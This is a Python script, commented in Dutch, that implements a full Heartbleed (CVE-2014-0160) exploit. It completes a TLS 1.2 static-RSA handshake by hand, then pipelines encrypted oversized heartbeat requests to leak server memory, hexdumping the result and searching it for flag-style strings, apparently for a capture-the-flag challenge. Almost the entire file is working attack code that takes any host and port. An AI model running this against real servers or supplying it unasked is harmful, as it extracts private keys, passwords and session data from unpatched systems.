#!/usr/bin/env python3
"""
heartbleed_full.py - Heartbleed (CVE-2014-0160) via een VOLLEDIG afgemaakte TLS 1.2
handshake + VERSLEUTELDE heartbeat. Voor servers die geen heartbeat midden in de
handshake accepteren (die de verbinding resetten), maar wel ná de handshake.

Alleen static-RSA-suites (geen ServerKeyExchange): AES128/256-CBC-SHA(256), AES128-GCM.
Benodigd: pip install pycryptodome.  (scapy niet nodig: rauwe socket.)

Gebruik:  python3 heartbleed_full.py HOST PORT [-v] [--leaks 30] [--selftest]
"""
import socket, struct, os, sys, re, hmac, hashlib, argparse, time
from Crypto.Cipher import AES

TLS12 = b"\x03\x03"
# suite -> (keylen, mac_hash, maclen, aead, prf_sha384)
SUITES = {0x2f:(16,"sha1",20,False,False), 0x35:(32,"sha1",20,False,False),
          0x3c:(16,"sha256",32,False,False), 0x3d:(32,"sha256",32,False,False),
          0x9c:(16,None,0,True,False), 0x9d:(32,None,0,True,True)}

def ext(t,d): return struct.pack(">H",t)+struct.pack(">H",len(d))+d
def P_hash(secret,seed,n,h):
    out=b""; A=seed
    while len(out)<n:
        A=hmac.new(secret,A,h).digest(); out+=hmac.new(secret,A+seed,h).digest()
    return out[:n]
def prf(secret,label,seed,n,sha384): return P_hash(secret,label+seed,n,hashlib.sha384 if sha384 else hashlib.sha256)

def client_hello(host):
    suites=b"".join(struct.pack(">H",x) for x in (0x2f,0x35,0x3c,0x3d,0x9c,0x9d))
    body=TLS12+os.urandom(32)+b"\x00"+struct.pack(">H",len(suites))+suites+b"\x01\x00"
    hn=host.encode()
    sni=ext(0,struct.pack(">H",len(hn)+3)+b"\x00"+struct.pack(">H",len(hn))+hn)
    sigalgs=ext(0x000d,struct.pack(">H",8)+bytes.fromhex("0401050106010201"))
    groups=ext(0x000a,struct.pack(">H",6)+bytes.fromhex("001700180019"))
    points=ext(0x000b,b"\x01\x00")
    hb=ext(0x000f,b"\x01")
    exts=sni+sigalgs+groups+points+hb
    body+=struct.pack(">H",len(exts))+exts
    return b"\x01"+struct.pack(">I",len(body))[1:]+body     # handshake-bericht (type 1)

def rec(ct,payload): return bytes([ct])+TLS12+struct.pack(">H",len(payload))+payload
def recv_all(s,n):
    b=b""
    while len(b)<n:
        try: d=s.recv(n-len(b))
        except (socket.timeout,TimeoutError): break
        if not d: break
        b+=d
    return b
def recv_record(s):
    h=recv_all(s,5)
    if len(h)<5: return None,b""
    return h[0],recv_all(s,struct.unpack(">H",h[3:5])[0])

# ----- cert -> RSA (n,e) : mini-DER -----
def tlvs(b):
    i=0;out=[]
    while i<len(b):
        t=b[i];l=b[i+1];i+=2
        if l&0x80: k=l&0x7f;l=int.from_bytes(b[i:i+k],"big");i+=k
        out.append((t,b[i:i+l]));i+=l
    return out
def find_rsa(der):
    best=[None]
    def w(b):
        for t,v in tlvs(b):
            if t==0x30:
                k=tlvs(v)
                if len(k)==2 and k[0][0]==2 and k[1][0]==2:
                    n=int.from_bytes(k[0][1],"big");e=int.from_bytes(k[1][1],"big")
                    if n.bit_length()>512 and (best[0] is None or n>best[0][0]): best[0]=(n,e)
                w(v)
            elif t==0x03: w(v[1:])
            elif t in (0xa0,0xa3): w(v)
    w(der); return best[0]

def pkcs1_encrypt(msg,n,e):
    k=(n.bit_length()+7)//8
    ps=b""
    while len(ps)<k-3-len(msg):
        x=os.urandom(1)
        if x!=b"\x00": ps+=x
    blk=b"\x00\x02"+ps+b"\x00"+msg
    return pow(int.from_bytes(blk,"big"),e,n).to_bytes(k,"big")

class Conn:
    def __init__(s,sock,suite,keys):
        s.sock=sock; s.suite=suite; s.cwseq=0; s.srseq=0
        s.keylen,s.machash,s.maclen,s.aead,s.sha384=SUITES[suite]
        (s.cmac,s.smac,s.cenc,s.senc,s.civ,s.siv)=keys
    def protect(s,ct,pt):
        if s.aead:
            exp=struct.pack(">Q",s.cwseq); nonce=s.civ+exp
            aad=struct.pack(">Q",s.cwseq)+bytes([ct])+TLS12+struct.pack(">H",len(pt))
            c=AES.new(s.cenc,AES.MODE_GCM,nonce=nonce); c.update(aad)
            ctext,tag=c.encrypt_and_digest(pt); body=exp+ctext+tag
        else:
            mac=hmac.new(s.cmac,struct.pack(">Q",s.cwseq)+bytes([ct])+TLS12+struct.pack(">H",len(pt))+pt,
                         getattr(hashlib,s.machash)).digest()
            content=pt+mac; padlen=16-(len(content)+1)%16
            iv=os.urandom(16)
            body=iv+AES.new(s.cenc,AES.MODE_CBC,iv).encrypt(content+bytes([padlen])*(padlen+1))
        s.cwseq+=1
        return rec(ct,body)
    def unprotect(s,ct,body):
        if s.aead:
            exp=body[:8]; nonce=s.siv+exp; data=body[8:]
            c=AES.new(s.senc,AES.MODE_GCM,nonce=nonce)
            try: pt=c.decrypt(data[:-16])
            except Exception: pt=b""
        else:
            iv=body[:16]; pt=AES.new(s.senc,AES.MODE_CBC,iv).decrypt(body[16:])
            pad=pt[-1]; pt=pt[:-(pad+1)][:-s.maclen] if s.maclen else pt[:-(pad+1)]
        s.srseq+=1
        return pt

def handshake(host,port,timeout,vb):
    s=socket.create_connection((host,port),timeout=timeout); s.settimeout(timeout)
    ch=client_hello(host); s.sendall(rec(22,ch))
    transcript=ch; server_hs=b""; suite=None; sr=None; cert=None; n=e=None
    t=time.time()
    while time.time()-t<timeout:
        ct,pay=recv_record(s)
        if ct is None: raise RuntimeError("verbinding dicht tijdens handshake")
        if vb: print(f"    <- type {ct} len {len(pay)}")
        if ct==22: server_hs+=pay
        if ct==21: raise RuntimeError(f"alert {pay[1] if len(pay)>1 else '?'} tijdens handshake")
        # parse wat we tot nu toe hebben
        done=False; i=0
        while i+4<=len(server_hs):
            ht=server_hs[i]; hl=int.from_bytes(server_hs[i+1:i+4],"big"); msg=server_hs[i:i+4+hl]
            if i+4+hl>len(server_hs): break
            if ht==2: suite=struct.unpack(">H",msg[4+2+32+1+msg[4+2+32]:4+2+32+1+msg[4+2+32]+2])[0]; sr=msg[6:38]
            if ht==11:
                o=7; clen=int.from_bytes(msg[o:o+3],"big"); cert=msg[o+3:o+3+clen]
            if ht==14: done=True
            i+=4+hl
        if done: break
    transcript+=server_hs
    n,e=find_rsa(cert)
    cr=ch[6:38]
    # premaster + ClientKeyExchange
    pms=TLS12+os.urandom(46)
    enc=pkcs1_encrypt(pms,n,e)
    cke=b"\x10"+struct.pack(">I",len(enc)+2)[1:]+struct.pack(">H",len(enc))+enc
    s.sendall(rec(22,cke)); transcript+=cke
    # sleutels
    keylen,machash,maclen,aead,sha384=SUITES[suite]
    master=prf(pms,b"master secret",cr+sr,48,sha384)
    if aead: need=2*keylen+2*4;
    else: need=2*maclen+2*keylen
    kb=prf(master,b"key expansion",sr+cr,need,sha384)
    if aead:
        cmac=smac=b""; cenc=kb[0:keylen]; senc=kb[keylen:2*keylen]; civ=kb[2*keylen:2*keylen+4]; siv=kb[2*keylen+4:2*keylen+8]
    else:
        cmac=kb[0:maclen]; smac=kb[maclen:2*maclen]; cenc=kb[2*maclen:2*maclen+keylen]; senc=kb[2*maclen+keylen:2*maclen+2*keylen]; civ=siv=b""
    conn=Conn(s,suite,(cmac,smac,cenc,senc,civ,siv))
    # client Finished
    thash=(hashlib.sha384 if sha384 else hashlib.sha256)(transcript).digest()
    vd=prf(master,b"client finished",thash,12,sha384)
    fin=b"\x14\x00\x00\x0c"+vd
    s.sendall(rec(20,b"\x01"))                 # ChangeCipherSpec
    s.sendall(conn.protect(22,fin))            # versleutelde Finished (seq 0)
    # NIET wachten op server-Finished: direct terug, zodat leak() meteen heartbeats pipelined.
    return s,conn

def leak(host,port,timeout,leaks,regex,vb,hexdump,burst,request):
    seen=b""; first=True
    hb_msg=b"\x01"+struct.pack(">H",0x4000)+b"\x00"*18   # type=request, len=16384, kleine payload+padding
    for attempt in range(leaks):
        try:
            s,conn=handshake(host,port,timeout,vb)
        except (ConnectionResetError,BrokenPipeError) as ex:
            print(f"[-] verbinding gereset tijdens handshake ({ex})."); return
        except Exception as ex:
            print(f"[-] handshake mislukt: {ex}"); return
        if first:
            print(f"[*] handshake OK, suite=0x{conn.suite:04x} — nu heartbeat(s) pipelinen"); first=False
        try:
            if request:                                   # optioneel eerst een HTTP-request
                s.sendall(conn.protect(23,b"GET / HTTP/1.1\r\nHost: "+host.encode()+b"\r\n\r\n"))
            for _ in range(burst):                         # burst heartbeats, direct achter de Finished
                s.sendall(conn.protect(24,hb_msg))
        except (BrokenPipeError,ConnectionResetError):
            print(f"[{attempt}] server sloot direct na handshake (geen heartbeat verwerkt)")
            if attempt>2: return
            continue
        got=0; t=time.time()
        try:
            while time.time()-t<timeout:
                ct,pay=recv_record(s)
                if ct is None: break
                if ct==24:
                    mem=conn.unprotect(24,pay); seen+=mem; got+=1
                    print(f"[{attempt}] gelekt: {len(mem)} bytes")
                    if hexdump:
                        for j in range(0,min(len(mem),160),16):
                            c=mem[j:j+16]; print("   %04x  %-47s %s"%(j,c.hex(" "),"".join(chr(x) if 32<=x<127 else "." for x in c)))
                elif ct==21:
                    if vb: print(f"[{attempt}] alert {pay[-1]} (geen heartbeat terug)")
                    break
                elif ct in (22,23):
                    try: conn.unprotect(ct,pay)
                    except Exception: pass
        except (BrokenPipeError,ConnectionResetError):
            pass
        s.close()
        m=re.search(regex.encode(),seen)
        if m: print("\n[+] FLAG:",m.group(0).decode()); return
        if attempt==0 and got==0:
            print("[!] handshake lukt maar geen enkele heartbeat-respons.")
            print("    -> probeer --request (eerst HTTP sturen) of --burst 10, en draai met -v.")
    print(f"\n[-] geen flag na {leaks} pogingen (gelekt in totaal: {len(seen)} bytes). Verhoog --leaks/--burst.")

def main():
    ap=argparse.ArgumentParser()
    ap.add_argument("host"); ap.add_argument("port",type=int)
    ap.add_argument("--leaks",type=int,default=30)
    ap.add_argument("--regex",default=r"cns\{[^}]*\}|CTF\{[^}]*\}|flag\{[^}]*\}")
    ap.add_argument("-v","--verbose",action="store_true")
    ap.add_argument("--hex",action="store_true")
    ap.add_argument("--burst",type=int,default=3,help="aantal heartbeats per verbinding")
    ap.add_argument("--request",action="store_true",help="stuur eerst een HTTP-GET, dan de heartbeat")
    ap.add_argument("--timeout",type=float,default=8)
    a=ap.parse_args()
    leak(a.host,a.port,a.timeout,a.leaks,a.regex,a.verbose,a.hex,a.burst,a.request)

if __name__=="__main__": main()